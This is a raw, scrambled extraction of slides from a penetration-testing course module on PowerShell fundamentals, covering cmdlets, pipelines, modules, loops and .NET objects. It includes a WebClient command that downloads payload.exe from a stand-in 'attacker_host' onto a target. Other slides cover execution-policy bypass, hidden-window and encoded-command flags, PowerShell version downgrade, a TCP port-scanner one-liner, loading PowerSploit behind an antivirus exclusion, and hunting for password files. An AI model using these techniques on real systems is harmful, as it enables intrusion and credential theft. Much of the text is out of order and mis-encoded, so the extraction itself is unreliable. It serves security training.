 PowerShell Fundamentals - Raw Content

> **Note**: This content has been organized into structured notes. See [[02 - PowerShell Fundamentals]] for the organized version.

---

# Extracted Slide Content
# Generated on: 07/31/2025 10:51:05
# Source: C:\Users\timgad info\Desktop\eCPPT - Penetration Testing Professional (NEW - 2024)\1. Resource Development & Initial Access\1. PowerShell for Pentesters\01 - Course\02 - PowerShell Fundamentals

## Slide 1 - slide1.js

**Objects**

---

## Slide 1 - slide1.js

**Modules**

---

## Slide 1 - slide1.js

**Scripts**

---

## Slide 1 - slide1.js

**Cmdlets**

---

## Slide 1 - slide1.js

**The PowerShell CLI**

---

## Slide 10 - slide10.js

**2.4.1 Loop Statements**

A â€œloopâ€ is a programming or scripting function which

body until a conditional statements returns â€œFalseâ€ or,

**boundaries.**

In other words, a loop will repeatedly execute code in its

iterates a statement, or condition based on specific

**returns no additional data.**

---

## Slide 10 - slide10.js

**2.5 Objects**

**objectives.**

This is just one example of how we can manipulate objects

**using their associated methods to help us meet our**

---

## Slide 10 - slide10.js

**,â€ similar to how we can chain**

**2.2.1 Pipelining**

**as â€œobjects.â€**

commands together in a Linux bash shell for instance

**Reference:** https://www.petri.com/understanding-the-powershell-pipeline

**known as â€œ**

**pipelining**

The results of all cmdlet output, are usually referred to

These objects can be further processed using what is

**with the Pipe Operator (|).**

---

## Slide 10 - slide10.js

**2.1 The PowerShell CLI**

**familiar blue console.**

Once we launch PowerShell, weÃ¢â‚¬â„¢re presented with the

---

## Slide 10 - slide10.js

**2.3.2 Import-Module**

Its usage and installation is straightforward, and we

should be able to get it up and running in just a few

**steps.**

---

## Slide 11 - slide11.js

**2.3.2 Import-Module**

**First, we download the PowerSploit package to our**

**Reference:** https://github.com/PowerShellMafia/PowerSploit/arch

**ive/master.zip**

**local machine from the following location:**

---

## Slide 11 - slide11.js

**()**

**2.4.1 Loop Statements**

**Â {something}Â**

**do**

**for**

**foreach**

**our purposes:**

PowerShell allows us to use a number of loop statements for

**until**

**while**

---

## Slide 11 - slide11.js

**) and returns a unique**

**) with the (**

**), then**

**2.2.1 Pipelining**

**â€ objects**

An example of this processing of cmdlet output objects

**Get-Process**

**list of process names.**

**parameter, and finally, selects the â€œ**

**ProcessName**

PS C:\\&gt; Get-Process | Sort-Object -Unique | Select-Object ProcessName

**Select-Object ProcessName**

**Sort-Object**

**sorts the list (**

**The above returns a list of processes (**

**-Unique**

with pipelines would be something like the following:

---

## Slide 11 - slide11.js

**/?â€Â**

**2.1.1 Basic Usage**

**help parameter:**

**Like most other programs found on Windows, the**

**line options. We can view these options with the**

**PowerShell executable has its own set of command**

**usual â€œ**

---

## Slide 11 - slide11.js

**.Net Framework object, or COM object.**

.Net Objects which greatly extends our capabilities using the

**2.5.1 Creating .NET Objects**

**â€ cmdlet to create an instance of a**

**â€ of the .NET Framework**

**â€œNew-Objectâ€ cmdlet.**

class, using fully qualified names of .NET classes, or, we can use

**Reference:** https://docs.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/new-object?view=powershell-6

**Reference:** https://msdn.microsoft.com/en-us/library/system.type(v=vs.110).aspx

In addition to using the built-in cmdlets to access a large number

**New-Object**

of objects, which we can then manipulate, we can also create

**the â€œProgIDâ€ of a COM object.**

**These can be either created as a â€œ**

**Type**

**We can use the â€œ**

---

## Slide 12 - slide12.js

**2.3.2 Import-Module**

C:\\users\\user\\Documents\\WindowsPowerShell\\Modules

environment variable. To find these paths, simply type the above

For our purposes, weâ€™ll use the local user\'s module path, which is

**in:**

**into your PowerShell Console:**

module paths specified by the â€œ$Env:PSModulePathâ€ PowerShell

**PS C:\\&gt; $Env:PSModulePath**

The PowerSploit modules will need to be copied into one of the

---

## Slide 12 - slide12.js

**$file = â€œC:\\ProgramData\\payload.exe&quot;**

$payload_url = &quot;https://attacker_host/payload.exe&quot;

**$webclient = New-Object System.Net.WebClient**

**$webclient.DownloadFile($payload_url,$file)**

.NET class with the â€œNew-Objectâ€ cmdlet, we can use the

**2.5.1 Creating .NET Objects**

â€œNet.WebClientâ€ .NET system class to download a file to a

As an example of creating a basic object based off of a

**PS C:\\&gt;Â**

**target system with the following code:**

---

## Slide 12 - slide12.js

**2.2.1 Pipelining**

PS C:\\&gt; Get-Process | Sort-Object -Unique | Select-Object ProcessName

---

## Slide 12 - slide12.js

**2.4.1 Loop Statements**

And as we can with mostly everything in PowerShell, we

can get help on any of those statements with the â€œGet-

**Helpâ€ cmdlet:**

**PS C:\\&gt; Get-Help about_Do**

**PS C:\\&gt; Get-Help about_For**

**PS C:\\&gt; Get-Help about_Foreach**

**PS C:\\&gt; Get-Help about_While**

---

## Slide 12 - slide12.js

**-?**

**2.1.1 Basic Usage**

**â€ as well and will be most useful**

**â€ parameter or â€œ**

**command prompt. (cmd.exe)**

**Help**

These options can alternatively be shown with the â€œ

when weâ€™re calling PowerShell from a standard Windows

---

## Slide 13 - slide13.js

**2.1.1 Basic Usage**

**Â .\\script.ps1**

**â€œUnrestrictedâ€ arguments.**

**C:\\&gt; powershell.exeÂ**

command line parameters we will use for our purposes:

**-ExecutionPolicy**

**-ExecutionPolicy Bypass**

**-ExecutionPolicy Unrestricted**

The following are some of the more common PowerShell.exe

The PowerShell execution policy determines which scripts if any,

we can run and can easily be disabled with the â€œBypassâ€ or

---

## Slide 13 - slide13.js

**{ $service.Name }**

**2.4.1 Loop Statements**

**as seen in the example below:**

**foreach ($service in $services)**

**Loop Body**

**Loop Statement**

**Loops are generally divided into two parts, a loop**

**PS C:\\&gt; $services = Get-Service**

**PS C:\\&gt;Â**

statement, and a loop body and will also contain variables

---

## Slide 13 - slide13.js

**1.**

**2.**

**2.5.1 Creating .NET Objects**

**3.**

**4.**

â€œDownloadFileâ€ method which downloads our payload.exe to the

â€œSystem.Net.WebClientâ€ .NET class, which is used to create a web

And finally, we call the $webclientâ€ variable with the

**client.**

In the example on the previous slide (line by line):

**our payload.**

**save the payload on the target system.**

**target.**

The â€œ$fileâ€ variable is then used as the location to which we want to

We create a variable called â€œ$webclientâ€ which instantiates the

We then create another variable ($payload_url), which is the url to

---

## Slide 13 - slide13.js

**2.3.2 Import-Module**

**of the contents of the PowerSploit archive into.**

our chosen Modules directory, where we will copy all

Weâ€™ll need to then create a â€œPowerSploitâ€ folder in

---

## Slide 13 - slide13.js

**&gt; uniq_procs.txt**

**(&gt;):**

**2.2.1 Pipelining**

operation to a file using a standard Redirect Operator

PS C:\\&gt; Get-Process | Sort-Object -Unique | Select-Object ProcessNameÃ‚Â

**We can also redirect the results of our pipeline**

---

## Slide 14 - slide14.js

**2.5.1 Creating .NET Objects**

and research on ways you can use the â€œNew-Objectâ€

cmdlet to create objects we can leverage for offensive

objects in the module that follows, but for now, experiment

**purposes.**

**Weâ€™ll see more examples of creating .NET and COM**

---

## Slide 14 - slide14.js

**2.1.1 Basic Usage**

**Â .\\script.ps1**

**Â parameter hides the Powershell**

**C:\\&gt; powershell.exeÂ**

**TheÂ**

**window when used with the â€œhiddenâ€ argument.**

**-WindowStyle**

**-WindowStyle Hidden**

**-WindowStyle:**

---

## Slide 14 - slide14.js

**{ $service.Name }**

**2.4.1 Loop Statements**

â€œ$serviceâ€ to contain each resulting object of the $services variable, and

finally, weâ€™re telling PowerShell to return the name of each $service

**foreach ($service in $services)**

In the first line, weâ€™re creating a variable called â€œ$servicesâ€ which will

**Loop Body**

**Loop Statement**

**PS C:\\&gt; $services = Get-Service**

**PS C:\\&gt;Â**

return the Get-Service objects collection as a result of running the â€œGet-

**Serviceâ€ cmdlet.**

We then use the â€œforeach()â€ loop statement to create a new variable

with the â€œ.Nameâ€ property in the loop body, between the {} brackets.

---

## Slide 14 - slide14.js

**2.2.2 Useful Cmdlets & Usage**

Letâ€™s now examine several examples of Cmdlet usage

**weâ€™ll find useful for our work.**

---

## Slide 14 - slide14.js

**2.3.2 Import-Module**

**Â Important note on PowerSploit and Antivirus:**

can create an exclude directory for your AV software for the

case, at detecting strings within the powershell scripts as being

**directory for now.**

malicious, or flagging on names of modules, etc. Either way, you

Many exploitation frameworks, will be detected as â€œhacking

purpose of this lesson and download the modules into that

This is somewhat â€œnormalâ€, itâ€™s Antivirus just doing its job, in this

toolsâ€ and other signatures by a number of Antivirus solutions.

---

## Slide 15 - slide15.js

**2.1.1 Basic Usage**

**Â parameter is used to specify a Command**

**Â to run.**

**â€œ& { Get-EventLog â€“LogName security }â€**

**C:\\&gt; powershell.exeÂ**

**-Command**

**-Command:**

**Get-Process**

**Reference:** https://docs.microsoft.com/en-

**orÂ**

**Script Block**

**TheÂ**

us/powershell/module/microsoft.powershell.core/about/about_script_blocks?view=powershell-6

---

## Slide 15 - slide15.js

**2.4.1 Loop Statements**

---

## Slide 15 - slide15.js

**2.3.2 Import-Module**

**â€œPowerSploitâ€, we can then launch a PowerShell**

**chosen module directory into a folder called**

**console.**

extracted it and copied all of its contents into our

**Once weâ€™ve downloaded the PowerSploit archive,**

---

## Slide 15 - slide15.js

Although we really only scratched the surface in regard to

capabilities and apply those to your offensive work.

even more useful things we can do with PowerShell for

In the next Module, weÃ¢â‚¬â„¢ll be covering specific toolsets and

**our purposes.**

**PowerShell Fundamentals - Conclusion**

PowerShell fundamentals, we encourage you to explore its

This concludes our lesson on PowerShell fundamentals.

---

## Slide 15 - slide15.js

**2.2.2.1 Get-Process**

**processes, as we saw in a previous example.**

The Get-Process cmdlet will give us a listing of all

---

## Slide 16 - slide16.js

**2.4.1.1 ForEach-Object**

**â€**

**â€ and â€œ**

â€œGet-Serviceâ€ and â€œForEach-Objectâ€ cmdlets and pipeline, as follows:

**cmdlets.**

**ForEach-Object**

Furthermore, we can use several built-in cmdlets for constructing loop

**Reference:** https://docs.microsoft.com/en-us/powershell/module/microsoft.powershell.core/foreach-object?view=powershell-6

**Reference:** https://docs.microsoft.com/en-us/powershell/module/microsoft.powershell.core/where-object?view=powershell-6

**PS C:\\&gt; Get-Service | ForEach-Object {$_.Name}**

**statements, specifically the â€œ**

The previous example could be similarly accomplished by using the

**Where-Object**

---

## Slide 16 - slide16.js

**2.3.2 Import-Module**

â€œGet-Moduleâ€ cmdlet, we can see itâ€™s now included in our list of

current session with the Import-Module cmdlet, and if we run the

**currently imported modules.**

**Get-Module**

**Import-Module PowerSploit**

**PS C:\\&gt;Â**

We can then import all of the PowerSploit modules into our

---

## Slide 16 - slide16.js

**2.2.2.1 Get-Process**

returns basic information as we can see, and is formatted in a

Running the â€œGet-Processâ€ cmdlet without any arguments

table-like format, which includes column names (properties).

---

## Slide 16 - slide16.js

**: https://docs.microsoft.com/en-**

**:Ã‚Â**

**Reference:** https://msdn.microsoft.com/en-

**New-Object**

**object?view=powershell-6**

**References**

**Type Class**

**us/library/system.type(v=vs.110).aspx**

us/powershell/module/microsoft.powershell.utility/new-

---

## Slide 16 - slide16.js

**$encodedCommand**

**2.1.1 Basic Usage**

**Â parameter is used to execute**

**base64 encoded scripts or commands.**

**C:\\&gt; powershell.exeÂ**

**-EncodedCommand**

**-EncodedCommand:**

**TheÂ**

---

## Slide 17 - slide17.js

**.\\script.ps1**

**2.1.1 Basic Usage**

**C:\\&gt; powershell.exeÂ**

**Donâ€™t load any powershell profiles.**

**-NoProfile**

**-NoProfile:**

**our operations.**

powershell executable is launched and can interfere with

**Profiles are essentially scripts that run when the**

---

## Slide 17 - slide17.js

**| Format-List ***

**2.2.2.1 Get-Process**

Â of the information (properties) associated with all of the

**all**

**argument.**

processes, we can pipe it to the â€œFormat-List *â€ cmdlet and wildcard

**properties.**

**PS C:\\&gt; Get-ProcessÂ**

This will give us a better idea of how we can filter the data for specific

**To getÂ**

---

## Slide 17 - slide17.js

**2.4.1.2 Where-Object**

â€ cmdlet allows us to select objects within a collection based

â€œPowershellâ€ directory, while piping that output to the â€œWhere-Objectâ€ cmdlet

example, weâ€™re using the â€œGet-ChildItemâ€ cmdlet to list the contents of a

**Reference:** https://docs.microsoft.com/en-us/powershell/module/microsoft.powershell.core/where-object?view=powershell-6

**name:**

on their property values in regard to when used for a loop. In the following

PS C:\\&gt; Get-ChildItem C:\\Powershell\\ | Where-Object {$_.Name -match &quot;xls&quot;}

**The â€œ**

**Where-Object**

with the -match parameter to only return files that contain â€œxlsâ€ within their

---

## Slide 17 - slide17.js

**2.3.2 Import-Module**

are many), we can use the â€œGet-Commandâ€ cmdlet, and specify

**Get-Command -Module PowerSploit**

**PS C:\\&gt;Â**

the PowerSploit module with the â€“Module parameter:

To list all of the PowerSploit associated cmdlets (of which there

---

## Slide 18 - slide18.js

**| Sort-Object -Unique |Â**

**2.2.2.1 Get-Process**

**Â andÂ**

**Â to their executables (in this example,**

Chrome and Firefox), by using the â€œFormat-Listâ€ cmdlet and also

**Format-List Path**

**Get-Process chrome, firefoxÂ**

**Reference:** https://github.com/rebootuser/LinEnum

**paths**

**processes**

**PS C:\\&gt;Â**

**specific**

**specifying the â€œPathâ€ property name.**

We can further extend this to get information aboutÂ

---

## Slide 18 - slide18.js

**1.0 or 2.0 or Â to complete certain tasks.**

**2.1.1 Basic Usage**

a more recent version and need to downgrade to Version

**Â parameter followed by a version**

**C:\\&gt; powershell.exe â€“Version 2**

**number as the argument to downgrade the version of**

**PowerShell.**

Requires that older versions are still installed on the target.

Useful in scenarios where youâ€™ve landed on a machine with

**-Version**

**-Version:**

**We can use theÂ**

---

## Slide 18 - slide18.js

$null) {echo $ip&quot;:&quot;$port&quot; - Closed&quot;;}else{echo $ip&quot;:&quot;$port&quot; -

**$ports) {try{$socket=New-Object**

$ports=(81,444);$ip=&quot;192.168.13.250&quot;; foreach ($port in

**2.4.1.3 Powershell TCP Port Scanner**

A great example of a useful loop which the uses the

â€œforeachâ€ statement, is a TCP Port Scanner we can create

**entirely via the shell as a one-liner:**

**Open&quot;; $socket = $null;}}**

**PS C:\\&gt;Â**

System.Net.Sockets.TcpClient($ip,$port);} catch{}; if ($socket -eq

---

## Slide 18 - slide18.js

**2.3.2 Import-Module**

Furthermore, there are help files for all of the modules. For help on a

**Get-Help Write-HihackDLL**

instance, getting help on the â€œWrite-HijackDLLâ€ PowerSploit cmdlet:

**PS C:\\&gt;Â**

specific PowerSploit cmdlet, we simply run the Get-Help cmdlet, for

---

## Slide 19 - slide19.js

**2.4.1.3 Powershell TCP Port Scanner**

â€œScan-Ports.ps1â€ file in this case, for easy execution:

**and $ip variables**

**Define $ports**

**PS C:\\Users\\user\\Desktop&gt; .\\Scan-Ports.ps1**

We can just as well put the contents of the above, into a

---

## Slide 19 - slide19.js

**2.1.1 Basic Usage**

**Â can also be**

**â€“enco**

**â€“W h**

**â€“Wi hi**

abbreviated, as long as the abbreviations are unique,

and additionally, are not required to be case-sensitive

**as well as their arguments,**

**-ec**

**either:**

**-EncodedCommand**

**-ep Bypass**

**-ex by**

**-ExecutionPolicy Bypass**

Furthermore, all of the PowerShell.exe command line

**parameters,Â**

**powershell.exeÂ**

**-WindowStyle Hidden**

---

## Slide 19 - slide19.js

**2.2.2.1 Get-Process**

**and associated PIDâ€™s (Id) for instance:**

Format-List cmdlet, and obtain the processes Paths,

**Format-List Path,Id**

**Reference:** https://github.com/rebootuser/LinEnum

PS C:\\&gt; Get-Process chrome, firefox | Sort-Object -Unique |Â

**We can also append multiple property names to the**

---

## Slide 19 - slide19.js

**2.3.2 Import-Module**

**offensive purposes in sections that follow.**

**We will cover other modules we can use for our**

---

## Slide 2 - slide2.js

**2.5 Objects**

Objects are essentially a representation of data that is

Objects are partly comprised of collections of properties, along

output as text most of the time, PowerShell is different in

**provided as a result of running a cmdlet.**

Rather than with other scripting languages where data is

that the data being output originates from classes within

**the .NET Framework in the form of â€œobjects.â€**

with â€œmethodsâ€ that we can use to manipulate the objects.

---

## Slide 2 - slide2.js

**, in simplest terms, is a set of PowerShell**

**2.3 Modules**

**AÂ**

functionalities grouped together in the form of a single file

**functionality of a module.**

**However, not all components are necessary for the**

**Reference:** https://docs.microsoft.com/en-us/powershell/scripting/developer/module/writing-a-windows-powershell-module?view=powershell-7

**module**

Modules are typically comprised of several components.

that will typically have a â€œ.psm1â€ file extension.

---

## Slide 2 - slide2.js

**2.4 Scripts**

an offensive tool, and most of the time, this is probably the most

common way we will utilize PowerShell for most tasks.

For the most part, weâ€™ll be dealing with the .ps1 file.

**PowerShell engine.**

PowerShell Scripts are usually identified by the â€œ.ps1â€ extension,

Scripts are another element of our leveraging of PowerShell as

the â€œ1â€ indicating not the version of PowerShell, but rather the

---

## Slide 2 - slide2.js

**(CLI).**

**2.1 The PowerShell CLI**

**a way to create tasks, functions, variables**

For our first task, we should become familiar with the

**Reference:** http://radar.oreilly.com/2013/06/powershell-command-line-introduction.html

in cmdlets, modules, functions, features, and provides

**interactively, and more, directly from the CLI.**

**PowerShell Command Line InterfaceÃ‚Â**

The PowerShell CLI provides us with access to built-

---

## Slide 2 - slide2.js

**(â€œ**

**) are a big part of how we will leverage**

**2.2 Cmdlets**

**â€œGet-Commandâ€**

**â€œGet-Helpâ€**

**As weâ€™ve seen in the previous section,Â**

**cmdlets**

**command-letsâ€**

**Reference:** https://docs.microsoft.com/en-us/powershell/scripting/developer/cmdlet/cmdlet-overview?view=powershell-7

PowerShell for our offensive purposes, two of which

**weâ€™ve already briefly covered:**

---

## Slide 20 - slide20.js

**: https://docs.microsoft.com/en-**

**ForEach-Object**

**object?view=powershell-6**

**References**

us/powershell/module/microsoft.powershell.core/foreach-

us/powershell/module/microsoft.powershell.core/where-

**Where-Object**

---

## Slide 20 - slide20.js

**binary-module?view=powershell-7**

**How to Write a PowerShell Binary Module**

**How to Write a PowerShell Script Module**

**Reference:** https://docs.microsoft.com/en-

**References**

**script-module?view=powershell-7**

us/powershell/scripting/developer/module/how-to-write-a-powershell-

---

## Slide 20 - slide20.js

**2.2.2.2 Get-ChildItem**

â€œAliases.â€ For instance, the â€œGet-ChildItemâ€ cmdlet which simply lists items

**ChildItem.â€**

in a directory, can be alternatively called by issuing the â€œlsâ€ command, which

**is an alias for the Get-ChildItem cmdlet.**

Something thatâ€™s good to know about cmdlets is that most of them have

We would get the same exact results by simply just running â€œGet-

---

## Slide 20 - slide20.js

**2.1.1 Basic Usage**

**Line options a bit later in modules that follow.**

**We will cover more of the PowerShell.exe Command**

---

## Slide 21 - slide21.js

**: http://go.microsoft.com/fwlink/?LinkId=141554**

**: https://github.com/PowerShellMafia/PowerSploit**

**: https://github.com/rebootuser/LinEnum**

**How to write a PowerShell module manifest**

**Reference:** https://docs.microsoft.com/en-

**Reference:** https://github.com/PowerShellMafia/PowerSploit/archive/master.zip

**LinEnum**

**module-manifest?view=powershell-7**

**New-Module**

**PowerSploit**

**PowerSploit-master.zip**

**References**

us/powershell/scripting/developer/module/how-to-write-a-powershell-

---

## Slide 21 - slide21.js

**2.2.2.2 Get-ChildItem**

**a cmdlet name, like in the following example:**

**â€œdir,â€ â€œgci,â€ and â€œls.â€**

â€œGet-Aliasâ€ cmdlet with the â€œ-Definitionâ€ parameter followed by

As we can see, the â€œGet-ChildItemâ€ cmdlet has three aliases,

PS C:\\Users&gt; Get-Alias -Definition Get-ChildItem

To find what the aliases are for a specific cmdlet, we can use the

---

## Slide 21 - slide21.js

**2.1.1.1 Get-Help**

**â€ cmdlet.**

**â€œ**

An extremely useful feature of the PowerShell CLI is the

function, alias, module or cmdlet that PowerShell is aware

**Get-Help**

Helpâ€ command to obtain information related to any

**Reference:** https://technet.microsoft.com/en-us/library/cc764318.aspx

name weâ€™re looking for information on, as an argument to

**of.**

Similar to *nix â€œMan Pages,â€ we can call upon the â€œGet-

**the â€œ**

We can do this by including the cmdlet, function or module

---

## Slide 22 - slide22.js

(used to return information about WMI objects) in conjunction

**2.2.2.3 Get-WmiObject**

**Â |Â**

**Â -Property ***

**an alias for the â€œSelect-Objectâ€ cmdlet.**

Another alias youâ€™ll see quite often is â€œselectâ€ when used in

arguments, and then selecting (select) all (*) properties

conjunction with other cmdlets in pipeline operations and is

**Get-WmiObject -class win32_operatingsystem**

In this example, weâ€™re using the â€œGet-WmiObjectâ€ cmdlet,

**PS C:\\&gt;Â**

related to that WMI object class; this returns all information

**related to the current operating system.**

**select**

with the â€œ-class win32_operatingsystemâ€ parameter and

---

## Slide 22 - slide22.js

**2.1.1.1 Get-Help**

**â€ cmdlet**

**Get-Help**

**itself:**

**PowerShell Help pages for the â€œ**

**We can see here that weâ€™re requesting the**

---

## Slide 22 - slide22.js

**: https://docs.microsoft.com/en-**

**powershell-module?view=powershell-7**

**References**

us/powershell/scripting/developer/module/writing-a-windows-

**Writing a Windows PowerShell Module**

---

## Slide 23 - slide23.js

**2.2.2.3 Get-WmiObject**

PS C:\\&gt; Get-WmiObject -class win32_operatingsystem | select -Property *

---

## Slide 23 - slide23.js

**2.1.1.1 Get-Help**

**Â parameter:**

**Full**

**-Full**

information on associated parameters, we can use theÂ

**PS C:\\&gt; Get-Help Get-ProcessÂ**

To get â€œfullâ€ help for any cmdlet, which includes detailed

---

## Slide 24 - slide24.js

**2.1.1.1 Get-Help**

**And if weâ€™d like to get examples on how to use a**

**-Examples**

**parameter.**

**PS C:\\&gt; Get-Help Get-ProcessÂ**

**specific cmdlet, we can use the â€œ-Examplesâ€**

---

## Slide 24 - slide24.js

**2.2.2.3 Get-WmiObject**

Alternatively, we could use the Format-List alias â€œflâ€ with the

**fl ***

PS C:\\&gt; Get-WmiObject -class win32_operatingsystem |Â

**the WMI Object:**

wildcard argument, and obtain the same list of all properties for

---

## Slide 25 - slide25.js

**2.1.1.1 Get-Help**

Â parameter to our command line, and will launch a web

Alternatively, if we want to get current Help pages from online

**browser to the corresponding help page:**

for any of the cmdlets or Functions, we can simply supply theÂ

**Online**

**-Online**

**PS C:\\&gt; Get-Help Get-HelpÂ**

---

## Slide 25 - slide25.js

**2.2.2.3 Get-WmiObject**

properties for all services with the â€œwin32_serviceâ€ class:

PS C:\\&gt; Get-WmiObject -class win32_service |Format-List *

regarding any WMI Class, for instance, getting a detailed list of

We can use the Get-WmiObject cmdlet to obtain information

---

## Slide 26 - slide26.js

**2.2.2.3 Get-WmiObject**

And we can further extend our pipeline and filtering operation

**arguments and paths to all service executables:**

just to give us â€œPathNameâ€ which includes command line

**Pathname**

PS C:\\&gt; Get-WmiObject -class win32_service |Sort-Object -Unique PathName | flÂ

---

## Slide 26 - slide26.js

**2.1.1.1 Get-Help**

**â€ cmdlet:**

**Help**

If weâ€™d like to update our locally installed help files for

**PowerShell via the CLI, we can do so with the â€œ**

**Update-**

---

## Slide 27 - slide27.js

**2.1.1.1 Get-Help**

**â€ cmdlet**

**can be found here:Â**

**Get-Help**

**Reference:** https://technet.microsoft.com/en-

**More information on using the â€œ**

**us/library/cc764318.aspx**

---

## Slide 27 - slide27.js

**2.2.2.4 Export-Csv**

**Â C:\\host_info.csv**

And of course, saving the information weâ€™re gathering to a file is

**and save the results in CSV format:**

**Export-Csv**

For this, we can pipe all of the output to the â€œExport-Csvâ€ cmdlet,

important as well. We can either redirect the output of the

**in a different format for processing.**

pipeline operation to a file with the (&gt;) Redirect Operator as we

PS C:\\&gt; Get-WmiObject -class win32_operatingsystem | fl * |Â

saw in an earlier example or sometimes, we may need the results

---

## Slide 28 - slide28.js

**2.2.2.5 Exploring the Registry**

**cd HKLM:\\**

**command:**

**For access to Windows Registry hives, PowerShell**

**provides a convenient method with the following**

**PS C:\\&gt;Ã‚Â**

---

## Slide 28 - slide28.js

**2.1.1.2 Get-Command**

**â€ cmdlet is another very useful**

**are available for us to use in PowerShell.**

**Get-Command**

It allows us to list all cmdlets, aliases, functions,

**one.**

**The â€œ**

workflows, filters, scripts and any applications that

---

## Slide 29 - slide29.js

**2.1.1.2 Get-Command**

**â€ cmdlet without arguments will**

For instance, we can list all functions related to modification of

**Get-Command**

**Get-Command â€“Name *Firewall***

**-Name**

**parameter to list any that are useful to us.**

**PS Â C:\\&gt;Â**

**Running the â€œ**

**simply list all commands, but we can also use theÂ**

**the Windows Firewall with the following command:**

---

## Slide 29 - slide29.js

**2.2.2.5 Exploring the Registry**

â€œcd,â€ which is the alias for â€œSet-Location,â€ and furthermore, list

**â€œlsâ€:**

cd .\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\

**ls**

**PS HKLM:\\&gt;Â**

PS HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\&gt;Â

the contents of our current hive with â€œGet-ChildItemâ€ cmdlet or

We can easily navigate into areas we might be interested in with

---

## Slide 3 - slide3.js

**2.2 Cmdlets**

Next, weÃ¢â‚¬â„¢ll cover some of the ways we can leverage

**other useful cmdlets for our purposes.**

---

## Slide 3 - slide3.js

* You may have to bypass the current execution policy (as shown earlier) before you execute the script of your choosing.

**.\\example.ps1**

**2.4 Scripts**

automate some tasks or be as complex as to contain parameters,

powershell console, using the (dot-backslash) .\\ notation for a

PowerShell scripts can contain as little as a few commands to

**PS C:\\&gt;Ã‚Â**

Running a powershell script is as simple as calling it from the

script arguments, loops, functions, and anything else related to

**script in our current directory*.**

the capabilities that PowerShell offers as a scripting language.

---

## Slide 3 - slide3.js

**2.3 Modules**

A directory which is used to contain all of the above.

**Â file.**

**AÂ**

**Additional Assemblies, Help files, or scripts.**

Any number of powershell scripts (.ps1) or other code files,

**Reference:** https://docs.microsoft.com/en-us/powershell/scripting/developer/module/how-to-write-a-powershell-module-manifest?view=powershell-7

**module manifest**

**such as a managed cmdlet assembly.**

The components that can make up a typical module are:

---

## Slide 3 - slide3.js

**%appdata%\\Microsoft\\Windows\\St**

**2.1 The PowerShell CLI**

**â€ directory.**

**â€œ**

**Alternatively, the shortcut to PowerShell**

**art Menu\\Programs\\Windows**

**can be found within the**

**In most cases, accessing the CLI is as**

**Menu.**

**PowerShell**

**simple as just typing â€œpowershellâ€ in the**

**Windows search field from the Start**

---

## Slide 3 - slide3.js

**2.5 Objects**

â€œFormat-List *â€ command, as weâ€™ve seen earlier, we get a

**Letâ€™s take the Get-Process cmdlet as an example.**

**list of all processes along with their properties.**

**When we run the Get-Process cmdlet along with the**

---

## Slide 30 - slide30.js

**: https://docs.microsoft.com/en-**

**: https://technet.microsoft.com/en-**

**About Script Blocks**

**Reference:** http://radar.oreilly.com/2013/06/powershell-command-

**line-introduction.html**

**out_script_blocks?view=powershell-6**

**PowerShell Command Line Introduction**

**References**

**us/library/cc764318.aspx**

us/powershell/module/microsoft.powershell.core/about/ab

**Using Cmdlet Help**

---

## Slide 30 - slide30.js

**2.2.2.6 Select-String**

**â€œpass*â€ in their contents:**

arguments is yet another useful PowerShell command we can

In the example below, we search for files of a .txt extension

**PS C:\\&gt;Â**

Select-String -Path C:\\users\\user\\Documents\\*.txt -Pattern pass*

The Select-String cmdlet along with the â€œ-Pathâ€ and â€œ-Patternâ€

use to scour the system for files containing certain strings.

within a user\'s â€œDocumentsâ€ directory, containing the string

---

## Slide 31 - slide31.js

**2.2.2.7 Get-Content**

**contents of the â€œpasswords.txtâ€ file.**

Get-Content C:\\Users\\user\\Documents\\passwords.txt

**PS C:\\&gt;Â**

We can then use the â€œGet-Contentâ€ cmdlet to display the full

---

## Slide 32 - slide32.js

**$_**

**2.2.2.7 Get-Content**

**Â *.txt |Â**

**Â {**

**Â C:\\users\\user\\DocumentsÂ**

**Â -PathÂ**

**Â -Pattern pass* }**

**â€**

**Alias for â€œ**

alias which is (%) and a script block {} that searches for the string â€œpass*â€ in all files in the

Alternatively, we can obtain the same results by using the â€œGet-ChildItemâ€ cmdlet alias with

**cmdlet (%)**

**cmdlet (sls)**

**-File**

files types of .txt with the â€œ-Fileâ€ parameter. Weâ€™ll then pipe that to the â€œForEach-Objectâ€

**ForEach-Object**

**ls -r**

path specified with the alias for the â€œSelect-Stringâ€ cmdlet (sls):

**PS C:\\&gt;Â**

**Select-String**

**sls**

**tasks.**

the recurse parameter (ls -r) which lists files within a directory recursively, then, search for

**value in the pipeline ($_)**

**Variable for current**

We will learn more about how we can use the â€œForEach-Objectâ€ cmdlet a bit later for certain

---

## Slide 33 - slide33.js

**2.2.2.8 Get-Service**

currently installed services and can be useful in the case we can

**escalation exploit.**

identify a service which might be vulnerable to a privilege

The â€œGet-Serviceâ€ cmdlet will get us information regarding

---

## Slide 34 - slide34.js

**2.2.2.8 Get-Service**

**Get-Service**

**PS C:\\&gt;Ã‚Â**

**returns a three column list of all services.**

**Running it without parameters or arguments simply**

---

## Slide 35 - slide35.js

**2.2.2.8 Get-Service**

â€œs*â€ in descending order and sorting by the â€œStatusâ€ property.

â€œSort-Objectâ€ cmdlet. In this example, all services starting with

Get-Service â€œs*â€ | Sort-Object Status -Descending

**PS C:\\&gt;Â**

We can extend those results, as weâ€™ve seen before, with the

---

## Slide 36 - slide36.js

As we can see, there are many ways and variations of using

**Cmdlets Conclusion**

cmdlets, pipelines and aliases we can leverage to conduct tasks

**commands we can use to achieve similar results.**

that are relevant to our objectives, and different ways to craft

---

## Slide 37 - slide37.js

**.NET Framework Class Library**

**: https://docs.microsoft.com/en-**

**: https://github.com/rebootuser/LinEnum**

**: https://msdn.microsoft.com/en-**

**Cmdlet Class**

**Cmdlets**

**Reference:** https://www.petri.com/understanding-the-powershell-pipeline

**LinEnum**

**overview?view=powershell-7**

**References**

**Understanding the PowerShell Pipeline**

**us/library/gg145045(v=vs.110).aspx**

us/library/system.management.automation.cmdlet(v=vs.85).aspx

**us/powershell/scripting/developer/cmdlet/cmdlet-**

---

## Slide 38 - slide38.js

**Reference:** https://technet.microsoft.com/en-us/library/hh750381.aspx

**References**

Windows PowerShell: The Many Ways to a Custom Object

---

## Slide 4 - slide4.js

**2.4 Scripts**

A very basic example of a PowerShell script which takes a

**â€œGet-Contentâ€ cmdlet on our variable.**

**example.ps1**

file name as an argument would be something like the

**following:**

for which it creates a variable called â€œ$file,â€ and runs the

The above script simply takes a file name as an argument

---
